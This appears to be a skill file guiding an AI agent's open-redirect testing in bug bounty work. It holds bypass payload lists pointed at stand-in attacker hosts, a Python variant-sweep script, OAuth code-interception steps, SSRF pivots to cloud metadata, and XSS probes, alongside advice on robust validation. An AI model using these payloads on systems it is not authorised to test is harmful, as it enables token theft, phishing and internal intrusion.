---
name: open-redirect
description: Open redirect testing for phishing pivots, OAuth token theft, and allowlist bypass
---

# Open Redirect

Open redirects enable phishing, OAuth/OIDC code and token theft, and allowlist bypass in server-side fetchers that follow redirects. Treat every redirect target as untrusted: canonicalize and enforce exact allowlists per scheme, host, and path.

## Attack Surface

**Server-Driven Redirects**
- HTTP 3xx Location

**Client-Driven Redirects**
- `window.location`, meta refresh, SPA routers

**OAuth/OIDC/SAML Flows**
- `redirect_uri`, `post_logout_redirect_uri`, `RelayState`, `returnTo`/`continue`/`next`

**Multi-Hop Chains**
- Only first hop validated

## High-Value Targets

- Login/logout, password reset, SSO/OAuth flows
- Payment gateways, email links, invite/verification
- Unsubscribe, language/locale switches
- `/out` or `/r` redirectors

## Reconnaissance

### Injection Points

- Params: `redirect`, `url`, `next`, `return_to`, `returnUrl`, `continue`, `goto`, `target`, `callback`, `out`, `dest`, `back`, `to`, `r`, `u`
- OAuth/OIDC/SAML: `redirect_uri`, `post_logout_redirect_uri`, `RelayState`, `state`
- SPA: `router.push`/`replace`, `location.assign`/`href`, meta refresh, `window.open`
- Headers: `Host`, `X-Forwarded-Host`/`Proto`, `Referer`; server-side Location echo

### Parser Differentials

**Userinfo**
- `https://trusted.com@evil.com` → validators parse host as trusted.com, browser navigates to evil.com
- Variants: `trusted.com%40evil.com`, `a%40evil.com%40trusted.com`

**Backslash and Slashes**
- `https://trusted.com\evil.com`, `https://trusted.com\@evil.com`, `///evil.com`, `/\evil.com`

**Whitespace and Control**
- `http%09://evil.com`, `http%0A://evil.com`, `trusted.com%09evil.com`

**Fragment and Query**
- `trusted.com#@evil.com`, `trusted.com?//@evil.com`, `?next=//evil.com#@trusted.com`

**Unicode and IDNA**
- Punycode/IDN: `truѕted.com` (Cyrillic), `trusted.com。evil.com` (full-width dot), trailing dot

### Encoding Bypasses

- Double encoding: `%2f%2fevil.com`, `%252f%252fevil.com`
- Mixed case and scheme smuggling: `hTtPs://evil.com`, `http:evil.com`
- IP variants: decimal 2130706433, octal 0177.0.0.1, hex 0x7f.1, IPv6 `[::ffff:127.0.0.1]`
- User-controlled path bases: `/out?url=/\evil.com`

## Key Vulnerabilities

### Allowlist Evasion

**Common Mistakes**
- Substring/regex contains checks: allows `trusted.com.evil.com`
- Wildcards: `*.trusted.com` also matches `attacker.trusted.com.evil.net`
- Missing scheme pinning: `data:`, `javascript:`, `file:`, `gopher:` accepted
- Case/IDN drift between validator and browser

**Robust Validation**
- Canonicalize with a single modern URL parser (WHATWG URL)
- Compare exact scheme, hostname (post-IDNA), and an explicit allowlist with optional exact path prefixes
- Require absolute HTTPS; reject protocol-relative `//` and unknown schemes

### OAuth/OIDC/SAML

**Redirect URI Abuse**
- Using an open redirect on a trusted domain for redirect_uri enables code interception
- Weak prefix/suffix checks: `https://trusted.com` → `https://trusted.com.evil.com`
- Path traversal/canonicalization: `/oauth/../../@evil.com`
- `post_logout_redirect_uri` often less strictly validated

### Client-Side Vectors

**JavaScript Redirects**
- `location.href`/`assign`/`replace` using user input
- Meta refresh `content=0;url=USER_INPUT`
- SPA routers: `router.push(searchParams.get('next'))`

### Reverse Proxies and Gateways

- Host/X-Forwarded-* may change absolute URL construction
- CDNs that follow redirects for link checking can leak tokens when chained

### SSRF Chaining

- Server-side fetchers (web previewers, link unfurlers) follow 3xx
- Combine with an open redirect on an allowlisted domain to pivot to internal targets (169.254.169.254, localhost)

## Exploitation Scenarios

### OAuth Code Interception

1. Set redirect_uri to `https://trusted.example/out?url=https://attacker.tld/cb`
2. IdP sends code to trusted.example which redirects to attacker.tld
3. Exchange code for tokens; demonstrate account access

### Post-login redirect

1. `/login?next=https://<id>.oast.fun/` — the victim signs in on the real site, then lands on yours
2. Proof is the landing (interactsh hit, browser tool URL) and anything the redirect carries (a token or code in the query/fragment). Never build a cloned login page

### Sweep the variants in one pass

```python
import requests, urllib.parse as up
base, param, evil = "https://target.com/login", "next", "baz-redir.oast.fun"
for p in ["https://"+evil, "//"+evil, "/\\"+evil, "\\/"+evil, "https:"+evil, "/%2F"+evil,
          "https://target.com@"+evil, "https://"+evil+"#@target.com", "https://target.com."+evil,
          "https://"+evil+"/target.com", "https://target.com%2F%2F"+evil, "//"+evil+"%E3%80%82",
          "/..//"+evil, "https://"+evil+"\\@target.com", "%09//"+evil]:
    r = requests.get(base, params={param: p}, allow_redirects=False, timeout=15)
    loc = r.headers.get("Location", "")
    host = up.urlsplit(up.urljoin(base, loc)).hostname or ""
    print(("ESCAPE " if host.endswith(evil) else "       ") + f"{r.status_code} {p!r} -> {loc!r}")
```

`requests` does not resolve backslashes as browsers do: confirm each `ESCAPE`
(and any `Location` starting with `/\` or `\/`) by opening it in the browser
tool. Client-side redirects (`location = next`) never show a `Location`
header — test those in the browser only.

### Internal Evasion

1. Server-side link unfurler fetches `https://trusted.example/out?u=http://169.254.169.254/latest/meta-data`
2. Redirect follows to metadata; confirm via timing/headers

## Testing Methodology

1. **Inventory surfaces** - Login/logout, password reset, SSO/OAuth flows, payment gateways, email links
2. **Build test matrix** - Scheme × host × path variants and encoding/unicode forms
3. **Compare behaviors** - Server-side validation vs browser navigation results
4. **Multi-hop testing** - Trusted-domain → redirector → external
5. **Prove impact** - Credential phishing, OAuth code interception, internal egress


## False Positives

- Redirects constrained to relative same-origin paths with robust normalization
- Exact pre-registered OAuth redirect_uri with strict verifier
- Validators using a single canonical parser and comparing post-IDNA host and scheme
- User prompts that show the exact final destination before navigating


## Pro Tips

1. Always compare server-side canonicalization to real browser navigation; differences reveal bypasses
2. Try userinfo, protocol-relative, Unicode/IDN, and IP numeric variants early
3. In OAuth, prioritize `post_logout_redirect_uri` and less-discussed flows; they're often looser
4. Exercise multi-hop across distinct subdomains and paths
5. For SSRF chaining, target services known to follow redirects
6. Favor allowlists of exact origins plus optional path prefixes
7. Keep a curated suite of redirect payloads per runtime (Java, Node, Python, Go)

## Probe → signal

| Probe | Vulnerable signal |
|---|---|
| `?next=https://attacker.tld` | `Location: https://attacker.tld` or JS navigation to it |
| `//attacker.tld`, `/\attacker.tld`, `\/attacker.tld`, `https:attacker.tld` | protocol-relative / backslash normalisation |
| `https://target.com@attacker.tld`, `https://attacker.tld#@target.com`, `https://target.com.attacker.tld`, `https://attacker.tld/target.com` | weak "contains/starts-with target.com" checks |
| `https://target.com%2F%2Fattacker.tld`, `%09`, `%0d%0a`, `%E3%80%82` (ideographic full stop) | decode/normalise differentials |
| `javascript:alert(document.domain)` (and `java%09script:`) in client-side redirects | XSS via redirect |
| Path-based: `https://target.com//attacker.tld/`, `/..//attacker.tld` | framework path normalisation |
| OAuth: `redirect_uri` on an allowlisted host that has an open redirect | code/token delivered to attacker (`protocols/oauth`) |

## Real-world patterns

`search_disclosed_reports(query="open redirect <chain>", vuln_class="open_redirect")`, e.g. `query="open redirect oauth token"`:

- MoPub (X) #683298 — XSS and open redirect on login ($1,540).
- Expedia #1788006 — open redirect in logout and login.
- Lovable #3599248 — bypass of an open-redirect fix via `/..//` path traversal.
- CS Money #905607 — open redirect leading to account takeover.

### From the disclosed-report library

Patterns the highest-paid public reports in this class share (query `search_disclosed_reports` for the full write-ups):

- **Escalate, do not report alone.** The paid open redirects were chained: OAuth `redirect_uri` and SSO token theft, `javascript:` after login (XSS), SAML `RelayState` carrying tokens.
- **Signature bypass by duplication.** Signed redirect endpoints that validate the first `url` parameter and redirect to the last.

## Proof standard (Baz)

- The request and the `Location` header (or the browser tool landing on your host).
- For a chain: the OAuth code/token arriving at your listener, or the XSS firing — report the chain, not the redirect.
- When an allowlist exists, show the blocked plain form next to the variant that passed.

## Triage reality

- Many programs list open redirect as out of scope or low unless chained (OAuth token theft, SSRF allowlist bypass, XSS via `javascript:`).
- Redirects that require a POST or a logged-in session, or that show an interstitial "you are leaving" page, are usually rejected.
## Tells from disclosed reports
- **Alone it's low; in OAuth or token flows it's ATO:** leaking `code` or `access_token` (LY page.line.me, pixiv `redirect_uri` traversal), authenticity tokens sent to any site (X), RelayState (GitLab $2.45k).
- **Parser tricks that worked:** `/\evil`, `//evil`, encoded characters producing a different punycode host, a path-based redirect (`inventory.upserve.com/http://google.com/`), and fixed redirects made vulnerable again by a new trick (Slack).
- **Login `next` accepting `javascript:`** turns it into XSS.
- **Non-ASCII byte after validation.** The check sees `https://attacker.com%ff@www.target.tv` (host = target), but the server converts the non-ASCII byte to `?` when writing `Location`, giving `https://attacker.com?@www.target.tv`. Put `%ff` or other high bytes before `@` and watch the real `Location` (Digits/Periscope, #108113).
- **Concat-without-slash host extension.** When the server prepends or appends the host without a separator, a bare suffix extends the host: `return_to=.mx%2F` becomes `shop.com.mx`, `/index.php/index.php.evil.com` becomes `www.target.com.evil.com`, `/.example.com` appends likewise. Try a bare TLD or dotted suffix you can register (Shopify #55546/#103772, HackerOne #320376, 8x8).
- **Server prefixes the host: lead with `@`.** If the value is glued after `https://host`, send `%40evil.com`, `@evil.com`, `/@evil.com` or `X_https@google.com` so the host becomes userinfo. A canonical-host redirect with no trailing slash does the same: `/@google.com` gives `Location: http://nl.site.org@google.com` (Identity.com #243474, fabric.io $280, WordPress nl).
- **Fragment hides the trusted suffix.** `https://evil.com%23%40trusted.com/path` (encoded `#@`) passes an endsWith/contains check and lands on evil.com (login.gov $150, Nutanix). `http://evil.com%2f.trusted.com/` passes endsWith but browsers treat `%2f` as a path separator (Badoo #99435).
- **Triple-slash and extra-slash paths.** `https://www.target.com///evil.com/?www.target.com/`, `/%2f%2f%2fevil.com%2f%3fwww.target.com`, `target.com//216.58.217.206/x`, `////////////evil.com`, `///;@evil.com`; a fix that strips `//` often falls to one more `%2f` or slash (Affirm $250, Omise $100, Uber $500, Lyst, tt-rss). Trailing `?target.com` makes the URL look legit in logs.
- **Single slash and scheme-case tricks.** `http:/evil.com` (Khan #6357), `Http:3627732462` (case bypass of the `http` check plus decimal IP, no slashes; Chaturbate #411723), `HTTPS%3A%2F%2Fevil.com` (case-sensitive scheme compare skips the proxy branch; HEY #3972760).
- **Parse-then-reserialize hosts.** `http:////evil.com/p` parses with host nil in Ruby URI, so the validator skips it, but `to_s` or the browser resolves evil.com (#156615). `\http://\`, `\evil.com` and `%5C%40` (`https://evil.com%5C%40www.tumblr.com`) hit the same class of gap.
- **Tomcat/Spring path params.** `//evil.com/..;/css` and `/..;/` survive normalisation that treats `;` as a segment (cloud.gov $150, MTN). Express/serve-static trailing-slash redirects echo the path: `//evil.com/%2f..` gives `Location: //evil.com/%2f../`.
- **Rails `redirect_to params.merge(...)` and host params.** `url_for` honors `host`, `protocol`, `port` params: `/dashboard/todos?page=1&host=evil.com` (GitLab #214034). Also check framework CVEs: Rails `redirect_to` host check (CVE-2023-22797, IBB $2400), HostAuthorization with `Host: evil.com#sub.allowed.tld` (#1047447), actionable_exceptions `location` (#904059), Airflow `/\`.
- **Invalid-scope/error redirect skips validation.** An OAuth authorize request with a bad `scope=ggg` and an arbitrary `redirect_uri` often redirects with `error=` before checking the URI; no client registration needed (pixiv #972601). On other IdPs, register your own client, then send a bad scope so the error goes to your URI. The IdP authorize URL is now an open redirector you can nest as a Facebook/Slack-style `redirect_uri` (IBB #26962 $3000, Shopify #55525 $500, Phabricator #3930 $400).
- **`response_type=token` fragment follows the 302.** Chain an app-path redirector inside a provider that accepts any path on the app domain; the `#access_token` survives to your host. Use a user-content host (SVG with onload on files.slack.com, custom-domain blog on the same trusted path) as the final hop (Slack $1000 and #6017, Phabricator #3596 $450).
- **Custom schemes and loose app callbacks.** `r=test://merch.target.com` was accepted and the `access_token` appended; any app registered for that scheme gets it (Streamlabs $200). Callbacks matching "any subdomain or subpath of the registered URL" give the code to `nonexisting.sub.target.com` once you take that host over (Ed #292825, GitHub OAuth app callback regex #3588801, cloud.gov UAA $750).
- **`state` or `RelayState` used as a return URL.** `state=http://evil.com` redirected after callback (Acronis #846389); base64 `state` URLs in a redirector (Badoo); `post_logout_redirect_uri` with junk `id_token_hint` (Nutanix). Test every parameter that comes back after the IdP round trip.
- **Error paths build Location from raw input.** A valid digest with one bad other param made the server fall into an error branch that redirected to `prejoin_data` (Chaturbate #400982 $250). Missing params on `/authorize` skipped the redirect_uri check (Identity.com #243001). Break one thing at a time and diff the redirect.
- **Referer and cookie-driven redirects.** "OK/back" buttons that navigate to `Referer` (Twitter #781673 $560, ExpressionEngine #236599, Kartpay); a `last_shop` cookie that decides the redirect host (Shopify #161991). Control the Referer from your page, or set the cookie through a sibling bug.
- **Host-header link poisoning.** `X-Forwarded-Host`, `Host`, or `?host=` is reflected into redirects and links in emails, language switchers and password-reset URLs (Omise #1444675 $300, login.gov #299835 $150, Mars #2341038 reset token). A reset link whose path param is attacker-controlled leaks the token.
- **Form-action redirects.** A param like `recipient=/evil.com` or `//0/messages` lands in a form `action`; the next click POSTs the CSRF `authenticity_token` to you. Dots blocked: use a single decimal IP `//3627732462` (Twitter #49759 $1400, #50752 $560).
- **Reflected into `<meta>` tags.** If your input lands inside `<meta content="...">`, close the quote and add `http-%00equiv="refresh"` (null byte defeats the Cloudflare filter) to get a client-side redirect (Streamlabs #978680).
- **Client-side loaders from query params.** Grep JS bundles for `location=` fed from `URLSearchParams` or base64: `redirect_url=base64(javascript:...)` (Nextcloud #1977222 $150). A redirect feeding a loader that fetches by URL is XSS: Grafana CVE-2025-4123 `/public/..%2F%5Cevil%2F%3f%2F..%2F..` (DoD #3286945).
- **Signed or interstitial redirectors have gaps.** Token `t` not bound to `u` (Zomato #143265); nested `?URL=https://site/?URL=http://evil` passes the first same-site hop (ExpressionEngine #339987); chain through a trusted redirector such as support.hackerone.com/zendesk or `google.com/url?url=` (H1 #111968, Avito); `//saml/sign_in` or `/users/%2E/saml/sign_in` dodges the warning regex (H1 #178345, #1139520).
- **Check every content type for the interstitial.** pixiv wrapped illust links in `jump.php` but not novel `[[jumpuri:...]]` links (#541862 $200). Warning pages that hide scheme/port (`ftp://evil:1337`), or show RTLO (`%E2%80%AE`) / control-byte-prefixed IDNs, get accepted as spoofing (Twitter #635597 $560, Semrush).
- **Allowlisted prefix plus traversal.** `https://checkout.shopify.com/<victim_id>/../<attacker_id>` reached attacker store content and its own redirect rules (Shopify #165046, #159522). The allowed host serving user-controlled redirect rules is itself the redirector.
- **Expired or claimable allowlist entries.** Wayback the old `r=` values; an allowlisted third-party domain expired for $3 and gave `access_token` theft (Streamlabs #1327742). Same for subdomains CNAMEd to a vendor you can sign up with (Teavana, Shopify windsor, nagli reports).
- **Firebase dynamic links.** A leaked key plus a regex that only needs `/brand.co/` in the path gives a branded short link to anywhere (Clario $300).
- **Mobile and hybrid apps.** Exported browsable WebView activities and push-notification webviews load any URL, sometimes with auth headers: session theft (PayPal/Venmo #401940/#424443, twimg). Electron wrappers trust the app origin, so a redirect lands attacker content inside the app window (HEY).
- **Top navigation from sandbox-less iframes.** Live-preview iframes without `sandbox` can `window.open(..., '_top')` (GitLab Web IDE #437142 $1000). `https://gitlab.com@example.com` was classed internal, so no `rel=noopener` was added, which enabled reverse tabnabbing (#212629); `url[text^]` AsciiDoc has the same gap (#213114; H1 #1145563 $500).
- **Redirect-then-redirect unauth endpoints.** SAML SLO (`/_saml/sloRedirect`), O365 autodiscover, `intent` pages, GitLab Pages `_redirects` (`//x`, `/\x`) and import `continue[to]=//evil.com` are frequent and unauthenticated. Weblate `next=///evil.com` via social auth.
- **Newline plus backslash-at against trusted-host checks.** `authorize_callback=https://%0Agoogle.com\@x.twitter.com` passed a suffix check while browsers landed on google.com (Twitter #294867); `http://evil.org/%00` beat a safe-redirect validator (Twitter #945990). Combine `%0A`, `%00`, `\` and `@` before the trusted suffix.
- **Link blocklists fall to the same tricks.** Twitter's link deny-list was beaten by chaining open redirects and an ideographic full stop U+3002 (#1032610); a trailing dot in the host defeated Slack's blocked link previews (#1102764). Test deny-lists as well as allowlists.
- **OAuth success redirect takes any domain.** An 8x8 OAuth init `successRedirectUrl` accepted arbitrary hosts and leaked the code (#770548). Look for `successRedirectUrl`, `returnUrl` and `callbackUrl` on connect/integrate flows, which are less tested than `redirect_uri`.
- **Triage notes.** Paid cases nearly all chain to token/code theft or XSS; plain redirects were $50-$300 at best. Rejected: editing href in devtools, QR scanner, broken link hijacking, expired domains in old emails/docs, redirects needing login with no impact.
